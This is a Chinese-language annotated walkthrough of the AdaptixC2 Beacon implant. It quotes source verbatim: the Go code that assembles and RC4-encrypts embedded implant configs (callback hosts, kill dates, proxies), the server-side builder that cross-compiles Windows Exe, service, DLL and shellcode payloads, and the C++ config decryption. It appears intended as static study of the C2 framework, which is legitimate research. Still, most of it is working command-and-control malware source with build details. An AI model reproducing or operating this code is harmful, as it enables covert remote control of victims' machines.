# 拆解注释 2：Beacon 内嵌配置、载荷构建与心跳（GenerateProfiles / AgentConfig / Agent / CreateAgent）

本篇逐段注释 Beacon 从“生成载荷”到“首次上线”的配置与加密链路：插件 `config.yaml`/`Makefile` 构建前提、`GenerateProfiles` 参数顺序与 `PackArray` 小端打包、`BuildPayload` 在服务端现场调用 MinGW g++ 编译 `config.cpp` 并链接生成 Exe/DLL/Shellcode 的流程、C++ `AgentConfig` 解外层 RC4 布局、`AgentInfo` 与 `Agent::BuildBeat` 心跳字段及双层密钥分工、Go `CreateAgent` 反序列化。

## 原文件与行范围

| 上游原文件（仓库相对路径） | 固定提交 | 本篇引用行范围 | 库内原文 |
| --- | --- | --- | --- |
| `AdaptixServer/extenders/beacon_agent/config.yaml` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 1–12 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/config.yaml) |
| `AdaptixServer/extenders/beacon_agent/Makefile` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 1–13 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/Makefile) |
| `AdaptixServer/extenders/beacon_agent/pl_main.go` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 296–301、305–335、357–419、420–472、503–528、538–548、599–631、689–741、744–803 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go) |
| `AdaptixServer/extenders/beacon_agent/pl_packer.go` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 14–74、111–128、147–170、171–219 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_packer.go) |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/AgentConfig.cpp` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 18–111 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/AgentConfig.cpp) |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Agent.cpp` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 18–149 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Agent.cpp) |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/AgentInfo.cpp` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 16–46 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/AgentInfo.cpp) |
| `AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Crypt.cpp` | `e99535c9ef4642190f7ea125c2983d1611f1a3f3` | 3–43 | [原文](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Crypt.cpp) |

> 说明：下方代码块为上游原文逐字节摘录（未改动换行、缩进与拼写）；「补写注释」为本库补写的中文解释，与原文分开排布。全部内容仅静态阅读，未编译、未加载、未运行。


## Agent 插件清单与构建依赖

### beacon agent 插件清单（`AdaptixServer/extenders/beacon_agent/config.yaml` 第 1–12 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/config.yaml)）：

```yaml
extender_type: "agent"
extender_file: "agent_beacon.so"
ax_file: "ax_config.axs"

agent_name: "beacon"
agent_watermark: "be4c0149"
listeners:
  - "BeaconHTTP"
  - "BeaconTCP"
  - "BeaconSMB"
  - "BeaconDNS"
multi_listeners: false
```

补写注释：

- `extender_type: "agent"` 走 `LoadPluginAgent` 分支；`agent_name: "beacon"`、`agent_watermark: "be4c0149"`（水印须为 8 位 hex，`TsAgentReg` 校验；`wm_agent_types["be4c0149"] = "beacon"` 用于心跳头解密后前 4 字节反查 agent 类型）。
- `listeners` 声明兼容四种监听器注册名：`BeaconHTTP`、`BeaconTCP`、`BeaconSMB`、`BeaconDNS`（对应生成配置里的 `protocol`：`http`、`bind_tcp`、`bind_smb`、`dns`）。
- `multi_listeners: false`：一个载荷生成请求只绑定一个监听器配置；在 `BuildPayload` 第 538 行还会硬性检查 `len(profile.ListenerProfiles) != 1` 并拒绝多监听器。与之对照 Gopher agent 的 `multi_listeners: true`。

### 插件构建 Makefile（`AdaptixServer/extenders/beacon_agent/Makefile` 第 1–13 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/Makefile)）：

```makefile
all: clean
	@ echo "    * Building agent_beacon plugin"
	@ mkdir dist
	@ cp config.yaml ax_config.axs ./dist/
	@ GOEXPERIMENT=jsonv2,greenteagc go build -buildmode=plugin -ldflags="-s -w" -o ./dist/agent_beacon.so pl_main.go pl_packer.go pl_utils.go pl_sideloading.go
	@ echo "      done..."

	@ echo "    * Building agent"
	@ (cd src_beacon && $(MAKE) --no-print-directory)
	@ mv src_beacon/objects_http ./dist/objects_http
	@ mv src_beacon/objects_smb ./dist/objects_smb
	@ mv src_beacon/objects_tcp ./dist/objects_tcp
	@ mv src_beacon/objects_dns ./dist/objects_dns
```

补写注释：

- 第一行目标先编译服务端插件：`GOEXPERIMENT=jsonv2,greenteagc go build -buildmode=plugin -ldflags="-s -w"`，产物 `agent_beacon.so` 与 `config.yaml`、`ax_config.axs` 放进 `dist/`。
- 随后进入 `src_beacon` 调用子 Makefile 预编译各协议所需的 C++ `.o` 目标文件目录（`objects_http`、`objects_smb`、`objects_tcp`、`objects_dns`）。也就是说仓库 `make` 阶段只预编译通用对象文件，具体配置是在每次生成载荷时单独编译 `config.o` 再链接的。
- `-buildmode=plugin` 与 `GOEXPERIMENT` 都要求构建端与运行服务端使用兼容的 Go 工具链与依赖版本（`go.mod` 指定 Go 1.25.4），Go 插件 ABI 不匹配会加载失败。


## 配置生成：GenerateProfiles 与内嵌 Profile 布局

### 对象文件清单与编译参数常量（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 296–301 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
	ObjectDir_http = "objects_http"
	ObjectDir_smb  = "objects_smb"
	ObjectDir_tcp  = "objects_tcp"
	ObjectDir_dns  = "objects_dns"
	ObjectFiles    = [...]string{"Agent", "AgentConfig", "AgentInfo", "ApiLoader", "beacon_functions", "bof_loader", "Boffer", "Commander", "crt", "Crypt", "Downloader", "Encoders", "JobsController", "MainAgent", "MemorySaver", "Packer", "Pivotter", "ProcLoader", "Proxyfire", "std", "utils", "WaitMask"}
	CFlags         = "-c -fno-builtin -fno-unwind-tables -fno-strict-aliasing -fno-ident -fno-stack-protector -fno-exceptions -fno-asynchronous-unwind-tables -fno-strict-overflow -fno-delete-null-pointer-checks -fpermissive -w -masm=intel -fPIC"
```

补写注释：

- `ObjectFiles` 是每次生成载荷都要参与链接的 22 个预编译 `.o` 名称（含 `Agent`、`AgentConfig`、`Commander`、`Crypt`、`MainAgent`、`Packer`、`WaitMask` 等）；`ConnectorHTTP`/`ConnectorSMB`/`ConnectorTCP`/`ConnectorDNS` 按协议额外拼接。
- `CFlags` 启用 `-nostdlib` 搭配（见第 571 行 `IatHiding` 时）的自定义 `crt`、`-fno-builtin -fno-exceptions -fno-stack-protector -masm=intel -fPIC` 等，说明载荷偏向无 CRT/少 IAT 的独立运行形态（`config.cpp` 也通过宏接收 profile）。

### GenerateProfiles 通用参数与监听器解析（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 305–335 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
func (p *PluginAgent) GenerateProfiles(profile adaptix.BuildProfile) ([][]byte, error) {
	var agentProfiles [][]byte

	for _, transportProfile := range profile.ListenerProfiles {

		var listenerMap map[string]any
		if err := json.Unmarshal(transportProfile.Profile, &listenerMap); err != nil {
			return nil, err
		}

		/// START CODE HERE

		var (
			generateConfig GenerateConfig
			params         []interface{}
		)

		err := json.Unmarshal([]byte(profile.AgentConfig), &generateConfig)
		if err != nil {
			return nil, err
		}

		agentWatermark, err := strconv.ParseInt(AgentWatermark, 16, 64)
		if err != nil {
			return nil, err
		}

		kill_date := 0
		if generateConfig.IsKillDate {
			dt := generateConfig.Killdate + " " + generateConfig.Killtime
			t, err := time.Parse("02.01.2006 15:04:05", dt)
```

补写注释：

- `GenerateProfiles` 遍历 `profile.ListenerProfiles` 逐个生成二进制 profile（`BuildPayload` 后续要求恰好 1 个）。
- `AgentWatermark` 与监听器 `Watermark` 都以 16 进制字符串解析成整数放进参数表：`agentWatermark` 是 agent 类型水印（`be4c0149`），`lWatermark` 是监听器实例水印（见下文 `params` 第 6 项）。

### kill_date、working_time、sleep 与前 6 个参数（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 357–370 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
		lWatermark, _ := strconv.ParseInt(transportProfile.Watermark, 16, 64)

		encrypt_key, _ := listenerMap["encrypt_key"].(string)
		encryptKey, err := hex.DecodeString(encrypt_key)
		if err != nil {
			return nil, err
		}

		params = append(params, int(agentWatermark))
		params = append(params, kill_date)
		params = append(params, working_time)
		params = append(params, sleepSeconds)
		params = append(params, generateConfig.Jitter)
		params = append(params, int(lWatermark))
```

补写注释：

- `kill_date`：默认 0（不过期），启用后按 `02.01.2006 15:04:05` 格式（日.月.年 时:分:秒）解析为 Unix 秒时间戳。
- `working_time`：默认 0，启用后把 `StartTime-EndTime` 编码成 4 字节位域整数（在 C++ `Agent::GetWorkingSleep` 中拆解，见下）。
- `sleepSeconds` 由 `parseDurationToSeconds` 把 UI 的时长字符串（如 `30m5s`）转成秒整数；`Jitter` 为整数百分比。
- `params` 前 6 项固定为：`[agent_type(watermark), kill_date, working_time, sleep_delay(秒), jitter_delay, listener_type(监听器水印 lWatermark)]`。注意此处 `agentWatermark` 是 `int(agentWatermark)` 放进 `PackArray` 小端序列化的。

### HTTP profile 参数组装前半段（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 372–419 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
		protocol, _ := listenerMap["protocol"].(string)
		switch protocol {

		case "http":

			lines, _ := listenerMap["callback_addresses"].([]interface{})
			UriRaw, _ := listenerMap["uri"].([]interface{})
			UserAgentRaw, _ := listenerMap["user_agent"].([]interface{})
			HostHeaderRaw, _ := listenerMap["host_header"].([]interface{})

			HttpMethod, _ := listenerMap["http_method"].(string)
			Ssl, _ := listenerMap["ssl"].(bool)
			ParameterName, _ := listenerMap["hb_header"].(string)
			RequestHeaders, _ := listenerMap["request_headers"].(string)

			var Hosts []string
			var Ports []int
			for _, i_line := range lines {
				line := strings.TrimSpace(i_line.(string))
				if line == "" {
					continue
				}

				host, portStr, _ := net.SplitHostPort(line)
				port, _ := strconv.Atoi(portStr)

				Hosts = append(Hosts, host)
				Ports = append(Ports, port)
			}
			c2Count := len(Hosts)

			var Uris []string
			for _, i_line := range UriRaw {
				u := strings.TrimSpace(i_line.(string))
				if u != "" {
					Uris = append(Uris, u)
				}
			}

			var UserAgents []string
			for _, i_line := range UserAgentRaw {
				ua := strings.TrimSpace(i_line.(string))
				if ua != "" {
					UserAgents = append(UserAgents, ua)
				}
			}

			var HostHeaders []string
```

补写注释：

- 按监听器 `protocol` 字段分支，`http` 分支从监听器 profile map 取出 `callback_addresses`、`uri`、`user_agent`、`host_header`、`http_method`、`ssl`、`hb_header`、`request_headers`。
- 对回调地址、`uri`、`user_agent` 做 TrimSpace 并丢弃空行（`HostHeaders` 同理见 420–425 行），生成 `Hosts`/`Ports` 平行数组与 `c2Count`。注意 `net.SplitHostPort` 与 `strconv.Atoi` 的 error 在此处用 `_` 忽略（第 395–396 行），若创建表单来源不可信产生脏值，host/port 可能静默变空/0；不过新建时已由监听器 `validConfig` 校验过一遍。

### HTTP profile 页面偏移与代理等参数（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 420–472 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
			for _, i_line := range HostHeaderRaw {
				hh := strings.TrimSpace(i_line.(string))
				if hh != "" {
					HostHeaders = append(HostHeaders, hh)
				}
			}

			WebPageOutput, _ := listenerMap["page-payload"].(string)
			ansOffset1 := strings.Index(WebPageOutput, "<<<PAYLOAD_DATA>>>")
			ansOffset2 := len(WebPageOutput[ansOffset1+len("<<<PAYLOAD_DATA>>>"):])

			rotationMode := 0 // 0=sequential, 1=random
			if generateConfig.RotationMode == "random" {
				rotationMode = 1
			}

			params = append(params, Ssl)
			params = append(params, c2Count)
			for i := 0; i < c2Count; i++ {
				params = append(params, Hosts[i])
				params = append(params, Ports[i])
			}
			params = append(params, HttpMethod)
			params = append(params, len(Uris))
			for _, u := range Uris {
				params = append(params, u)
			}
			params = append(params, ParameterName)
			params = append(params, len(UserAgents))
			for _, ua := range UserAgents {
				params = append(params, ua)
			}
			params = append(params, RequestHeaders)
			params = append(params, ansOffset1)
			params = append(params, ansOffset2)
			params = append(params, len(HostHeaders))
			for _, hh := range HostHeaders {
				params = append(params, hh)
			}
			params = append(params, rotationMode)
			proxyType := 0 // 0=none, 1=http, 2=https
			if generateConfig.UseProxy {
				if generateConfig.ProxyType == "https" {
					proxyType = 2
				} else {
					proxyType = 1 // default to http
				}
			}
			params = append(params, proxyType)
			params = append(params, generateConfig.ProxyHost)
			params = append(params, generateConfig.ProxyPort)
			params = append(params, generateConfig.ProxyUsername)
			params = append(params, generateConfig.ProxyPassword)
```

补写注释：

- 第 428–429 行计算响应模板偏移：`ansOffset1 = strings.Index(WebPageOutput, "<<<PAYLOAD_DATA>>>")`（占位符起始字节下标）；`ansOffset2 = len(WebPageOutput[ansOffset1+len("<<<PAYLOAD_DATA>>>"):])`（占位符**之后**的剩余字节长度）。它们被放进 `params` 的第 453–454 项（第 453 行 `ansOffset1`、第 454 行 `ansOffset2`）。
- 客户端 `AgentConfig.cpp:63–64` 读出这两个值后令 `ans_pre_size = ansOffset1`、`ans_size = ansOffset2 + ans_pre_size`；之后 `ConnectorHTTP::RecvData()` 返回 `recvData + ans_pre_size`（跳过前缀），`RecvSize()` 返回 `recvSize - ans_size`（总长减去前缀与后缀长度）。这样**无需 Base64 解码、也无需解析 JSON**，直接从 HTTP 响应体字节切片拿到密文。
- `rotationMode`：`0` 顺序轮换（URI/UA/server/Host 各自下标模长度递增），`1` 随机选取；`proxyType`：`0` 无、`1` HTTP、`2` HTTPS，附带代理主机、端口、账号、密码。

### PackArray 打包、RC4 加密与外层布局（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 503–528 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
		packedParams, err := PackArray(params)
		if err != nil {
			return nil, err
		}

		cryptParams, err := RC4Crypt(packedParams, encryptKey)
		if err != nil {
			return nil, err
		}

		profileArray := []interface{}{len(cryptParams), cryptParams, encryptKey}
		packedProfile, err := PackArray(profileArray)
		if err != nil {
			return nil, err
		}

		profileString := ""
		for _, b := range packedProfile {
			profileString += fmt.Sprintf("\\x%02x", b)
		}
		agentProfiles = append(agentProfiles, []byte(profileString))

		/// END CODE HERE
	}
	return agentProfiles, nil
}
```

补写注释：

- `PackArray(params)` 把全部参数序列化成小端字节流（`int` 4 字节小端、`string` 4 字节小端长度 + 字符串字节（不足补 NUL）、`bool` 1 字节、`[]byte` 原样平铺不写长度——见 `pl_packer.go` 段）。
- 用 `encrypt_key`（hex 解码出的 16 字节）做 RC4 加密得到 `cryptParams`。
- 外层 `profileArray` 由三部分组成：`int` 类型的 `len(cryptParams)`（4 字节**小端**）、`cryptParams`（`[]byte` 平铺密文）、`encryptKey`（`[]byte` 平铺原始 16 字节密钥）。因此完整内嵌 profile 字节布局为：

  `[uint32 LE 密文长度][RC4(内层参数小端序列化) 密文][16 字节静态 encrypt_key]`

  外层总长度为 `4 + len(cryptParams) + 16`。代码把每个字节格式化为 4 字符的 `\xNN` 字符串（`profileString`）供 `-DPROFILE` 宏传给 C++ 编译器。C++ `AgentConfig` 正是先读小端 `profileSize`，再从 `buffer + 4 + profileSize` 取回那 16 字节密钥，就地 RC4 解密 `buffer+4` 起始的 `profileSize` 字节，随后继续用 `Unpack32`（小端）顺序读取内层参数——前后完全闭环。


## 载荷构建 BuildPayload（服务端现场编译链接）

### BuildPayload 单监听器限制与编译器选择（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 538–548 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
	if len(profile.ListenerProfiles) != 1 || len(agentProfiles) != 1 {
		return nil, "", errors.New("only one listener profile is supported")
	}
	listenerProfile := profile.ListenerProfiles[0].Profile
	agentProfile := agentProfiles[0]

	var listenerMap map[string]any
	if err := json.Unmarshal(listenerProfile, &listenerMap); err != nil {
		return nil, "", err
	}

```

补写注释：

- `BuildPayload` 第一关就是拒绝多监听器 profile（`only one listener profile is supported`），与 `multi_listeners: false` 一致。后半段的链接格式与编译器选择见下一块。

### config.cpp 现场编译与交叉编译器（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 599–631 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
	if generateConfig.Arch == "x86" {
		Compiler = "i686-w64-mingw32-g++"
		Ext = ".x86.o"
		stubPath = currentDir + "/" + ObjectDir + "/stub.x86.bin"
		Filename = "agent.x86"
	} else {
		Compiler = "x86_64-w64-mingw32-g++"
		Ext = ".x64.o"
		stubPath = currentDir + "/" + ObjectDir + "/stub.x64.bin"
		Filename = "agent.x64"
	}

	svcName := ""
	for _, char := range generateConfig.SvcName {
		svcName += fmt.Sprintf("\\x%02x", char)
	}

	agentProfileSize := len(agentProfile) / 4
	if generateConfig.Format == "Service Exe" {
		cmdConfig = fmt.Sprintf("%s %s %s/config.cpp -DBUILD_SVC -DSERVICE_NAME='\"%s\"' -DPROFILE='\"%s\"' -DPROFILE_SIZE=%d -o %s/config.o", Compiler, cFlags, ObjectDir, svcName, string(agentProfile), agentProfileSize, tempDir)
	} else {
		cmdConfig = fmt.Sprintf("%s %s %s/config.cpp -DPROFILE='\"%s\"' -DPROFILE_SIZE=%d -o %s/config.o", Compiler, cFlags, ObjectDir, string(agentProfile), agentProfileSize, tempDir)
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, "Compiling configuration...")

	var buildArgsConfig []string
	buildArgsConfig = append(buildArgsConfig, "-c", cmdConfig)
	err = Ts.TsAgentBuildExecute(profile.BuilderId, currentDir, "sh", buildArgsConfig...)
	if err != nil {
		_ = os.RemoveAll(tempDir)
		return nil, "", err
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_SUCCESS, "Configuration compiled successfully")
```

补写注释：

- `Arch` 为 `x86` 时选 `i686-w64-mingw32-g++`，否则选 `x86_64-w64-mingw32-g++`。`agentProfileSize := len(agentProfile) / 4`：因为 `agentProfile` 是 `\xNN` 文本，每字节正好 4 个字符，除以 4 还原字节数。
- 通过 `Ts.TsAgentBuildExecute(..., "sh", "-c", cmdConfig)` 在 **Teamserver 本机**执行 shell 命令调用 `g++` 编译 `config.cpp`：`-DPROFILE='"<\\xNN...>"' -DPROFILE_SIZE=<字节数>`（Service Exe 额外 `-DBUILD_SVC -DSERVICE_NAME=...`），生成临时目录下的 `config.o`。
- 前提与平台限制：Teamserver 运行环境必须存在 POSIX `sh`、MinGW 交叉 g++ 与预编译好的 `objects_*` 目录（官方构建在 Linux 类环境进行）；Windows 原生服务端即使能编译 Go 代码，也无法直接走这套 `sh` + 交叉 g++ 构建链，且 Go 官方 `plugin` 包在 Windows 服务端本来就不支持加载 `.so`。

### 四种输出格式与 Shellcode 拼接（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 689–741 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
	} else if generateConfig.Format == "Shellcode" {
		Files += ObjectDir + "/main_shellcode" + Ext
		lFlags += " -shared"
		buildPath = tempDir + "/file.dll"
		Filename += ".bin"
		if generateConfig.IatHiding {
			if generateConfig.Arch == "x86" {
				lFlags += " -Wl,-e,_DllMain@12"
			} else {
				lFlags += " -Wl,-e,DllMain"
			}
		}
	} else {
		_ = os.RemoveAll(tempDir)
		return nil, "", errors.New("unknown file format")
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Output format: %s, Filename: %s", generateConfig.Format, Filename))
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, "Linking payload...")

	var buildArgs []string
	buildArgs = append(buildArgs, strings.Fields(lFlags)...)
	buildArgs = append(buildArgs, strings.Fields(Files)...)
	if postLibs != "" {
		buildArgs = append(buildArgs, strings.Fields(postLibs)...)
	}
	buildArgs = append(buildArgs, "-o", buildPath)

	err = Ts.TsAgentBuildExecute(profile.BuilderId, currentDir, Compiler, buildArgs...)
	if err != nil {
		_ = os.RemoveAll(tempDir)
		return nil, "", err
	}

	buildContent, err := os.ReadFile(buildPath)
	if err != nil {
		return nil, "", err
	}
	_ = os.RemoveAll(tempDir)

	if generateConfig.Format == "Shellcode" {
		stubContent, err := os.ReadFile(stubPath)
		if err != nil {
			return nil, "", err
		}
		Payload = append(stubContent, buildContent...)
	} else {
		Payload = buildContent
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Payload size: %d bytes", len(Payload)))

	/// END CODE HERE

	return Payload, Filename, nil
```

补写注释：

- `Exe`、`Service Exe`、`DLL` 直接链接 `config.o` + 协议 `Connector*.o` + `ObjectFiles` 生成 PE 文件（分别链接 `main`、`main_service`、`main_dll` 入口对象）。
- `Shellcode`（第 689–700、728–733 行）：先按 `-shared` 链接出 `file.dll`，再把预编译的 `stub.x64.bin`/`stub.x86.bin`（`stubPath`）**前置拼接**到编译产物的 PE 字节前面（`append(stubContent, buildContent...)`），输出 `agent.x64.bin` 等文件名。这里的 stub 是加载引导头，配置已经编译进后面的 PE/DLL 映像中，而不是对固定偏移做二进制 patch。
- 链接直接调用 `Compiler`（不经 `sh`），成功读回产物后删除 `tempDir` 临时目录（`os.RemoveAll(tempDir)`）。


## Go 侧序列化器：大端 Parse 与小端 PackArray 并存

### CheckPacker 预检长度（`AdaptixServer/extenders/beacon_agent/pl_packer.go` 第 14–74 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_packer.go)）：

```go
func CreatePacker(buffer []byte) *Packer {
	return &Packer{
		buffer: buffer,
	}
}

func (p *Packer) Size() uint {
	return uint(len(p.buffer))
}

func (p *Packer) CheckPacker(types []string) bool {

	packerSize := p.Size()

	for _, t := range types {
		switch t {

		case "byte":
			if packerSize < 1 {
				return false
			}
			packerSize -= 1

		case "word":
			if packerSize < 2 {
				return false
			}
			packerSize -= 2

		case "int":
			if packerSize < 4 {
				return false
			}
			packerSize -= 4

		case "long":
			if packerSize < 8 {
				return false
			}
			packerSize -= 8

		case "array":
			if packerSize < 4 {
				return false
			}

			index := p.Size() - packerSize
			value := make([]byte, 4)
			copy(value, p.buffer[index:index+4])
			length := uint(binary.BigEndian.Uint32(value))
			packerSize -= 4

			if packerSize < length {
				return false
			}
			packerSize -= length
		}
	}
	return true
}

```

补写注释：

- `Packer` 仅包装 `buffer []byte`，`Size()` 返回剩余未读长度；`Parse*` 每读一个字段就从 `p.buffer` 头部切掉已读字节。
- `CheckPacker(types)` 按给定类型序列做“试算长度”：逐个扣减 `byte`(1)/`word`(2)/`int`(4)/`long`(8)，遇到 `array` 则从当前偏移读 4 字节**大端**长度并扣减 `4+length`。只要中间某步剩余长度不够就返回 `false`；它**不修改**真正的 `p.buffer` 偏移（只改局部 `packerSize`），供 `CreateAgent`/`ProcessData` 在正式解析前验证包结构完整。

### ParseInt32（大端）与越界保护（`AdaptixServer/extenders/beacon_agent/pl_packer.go` 第 111–128 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_packer.go)）：

```go
func (p *Packer) ParseInt32() uint {
	var value = make([]byte, 4)

	if p.Size() >= 4 {
		if p.Size() == 4 {
			copy(value, p.buffer[:p.Size()])
			p.buffer = []byte{}
		} else {
			copy(value, p.buffer[:4])
			p.buffer = p.buffer[4:]
		}
	} else {
		return 0
	}

	return uint(binary.BigEndian.Uint32(value))
}

```

补写注释：

- `ParseInt32` 读取前 4 字节并用 `binary.BigEndian.Uint32`（第 126 行，紧随摘录的 125 行之后）转换——**大端**。当剩余不足 4 字节时返回 `0` 且不推进 `buffer`（注意这会让剩余字节保持原样，如果调用方不检查 `Size()` 可能死循环或后续字段错位；正式入口前均有 `CheckPacker` 把关）。

### ParseBytes 与 ParseString（大端长度前缀）（`AdaptixServer/extenders/beacon_agent/pl_packer.go` 第 147–170 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_packer.go)）：

```go
func (p *Packer) ParseBytes() []byte {
	size := p.ParseInt32()

	if p.Size() < size {
		return make([]byte, 0)
	}

	b := p.buffer[:size]
	p.buffer = p.buffer[size:]
	return b
}

func (p *Packer) ParseString() string {
	size := p.ParseInt32()

	if p.Size() < size {
		return ""
	}

	b := p.buffer[:size]
	p.buffer = p.buffer[size:]
	return string(bytes.Trim(b, "\x00"))
}

```

补写注释：

- `ParseBytes` 先 `ParseInt32()` 读 4 字节大端长度，再切出对应字节返回（若长度超过剩余则返回空切片，但注意此时长度前缀的 4 字节已被 `ParseInt32` 消费，失败后游标停在数据区）。
- `ParseString` 同样按 4 字节大端长度读取，最后 `bytes.Trim(b, "\x00")` 去掉首尾 NUL。与 C++ `PackStringA` 用 `Pack32`（大端长度、不带 NUL 结尾）写入正好对应。

### PackArray（小端序列化，下发方向）（`AdaptixServer/extenders/beacon_agent/pl_packer.go` 第 171–219 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_packer.go)）：

```go
func PackArray(array []interface{}) ([]byte, error) {
	var packData []byte

	for i := range array {

		switch array[i].(type) {

		case []byte:
			val := array[i].([]byte)
			packData = append(packData, val...)
			break

		case string:
			size := make([]byte, 4)
			val := array[i].(string)
			if len(val) != 0 {
				if !strings.HasSuffix(val, "\x00") {
					val += "\x00"
				}
			}
			binary.LittleEndian.PutUint32(size, uint32(len(val)))
			packData = append(packData, size...)
			packData = append(packData, []byte(val)...)
			break

		case int:
			num := make([]byte, 4)
			val := array[i].(int)
			binary.LittleEndian.PutUint32(num, uint32(val))
			packData = append(packData, num...)
			break

		case bool:
			b := array[i].(bool)
			var bt = make([]byte, 1)
			bt[0] = 0
			if b {
				bt[0] = 1
			}
			packData = append(packData, bt...)
			break

		default:
			return nil, errors.New("PackArray unknown type")
		}
	}

	return packData, nil
}
```

补写注释：

- 与 `Packer` 解析方向相反，`PackArray` 用于**服务端→客户端下发**及内嵌 profile：`int` 用 `binary.LittleEndian` 写 4 字节；`string` 若不为空且末尾不是 NUL 则补一个 `\x00`，再写 4 字节小端长度；`bool` 写 1 字节 `0`/`1`；`[]byte` 直接原样 append（**不写长度前缀**，消费方必须事先知道长度或按结构边界读取）。
- C++ 侧读取这套下发数据用的是 `Packer::Unpack32`（`memcpy` 到 x86/x64 本机变量，即小端）与 `UnpackBytes`（内部调 `Unpack32`），两边同样闭环。总结一句：**上行（Beacon→Server）用 C++ `Pack32`/`Go Parse*` 大端族；下行与内嵌配置（Server→Beacon / Builder→载荷）用 `Go PackArray`/`C++ Unpack32` 小端族**，两套格式各自配对一致，并非字节序写错的 bug。


## C++ 侧配置解包与 Agent 身份/心跳构造

### AgentConfig 构造函数：解外层、RC4 与按协议解内层（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/AgentConfig.cpp` 第 18–111 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/AgentConfig.cpp)）：

```cpp
AgentConfig::AgentConfig()
{
	ULONG length       = 0;
	ULONG size         = getProfileSize();
	CHAR* ProfileBytes = (CHAR*) MemAllocLocal(size);
	memcpy(ProfileBytes, getProfile(), size);

	Packer* packer = new Packer((BYTE*)ProfileBytes, size);
	ULONG profileSize = packer->Unpack32();

	this->encrypt_key = (PBYTE) MemAllocLocal(16);
	memcpy(this->encrypt_key, packer->data() + 4 + profileSize, 16);

	DecryptRC4(packer->data()+4, profileSize, this->encrypt_key, 16);
	
	this->agent_type   = packer->Unpack32();
	this->kill_date    = packer->Unpack32();
	this->working_time = packer->Unpack32();
	this->sleep_delay  = packer->Unpack32();
	this->jitter_delay = packer->Unpack32();

#if defined(BEACON_HTTP)
	this->listener_type = packer->Unpack32();

	this->profile.use_ssl        = packer->Unpack8();
	this->profile.servers_count  = packer->Unpack32();
	this->profile.servers        = (BYTE**) MemAllocLocal(this->profile.servers_count * sizeof(LPVOID) );
	this->profile.ports          = (WORD*)  MemAllocLocal(this->profile.servers_count * sizeof(WORD) );
	for (int i = 0; i < this->profile.servers_count; i++) {
		this->profile.servers[i] = packer->UnpackBytesCopy(&length);
		this->profile.ports[i]   = (WORD) packer->Unpack32();
	}
	this->profile.http_method = packer->UnpackBytesCopy(&length);
	this->profile.uri_count   = packer->Unpack32();
	this->profile.uris        = (BYTE**)MemAllocLocal(this->profile.uri_count * sizeof(LPVOID));
	for (ULONG i = 0; i < this->profile.uri_count; i++) {
		this->profile.uris[i] = packer->UnpackBytesCopy(&length);
	}
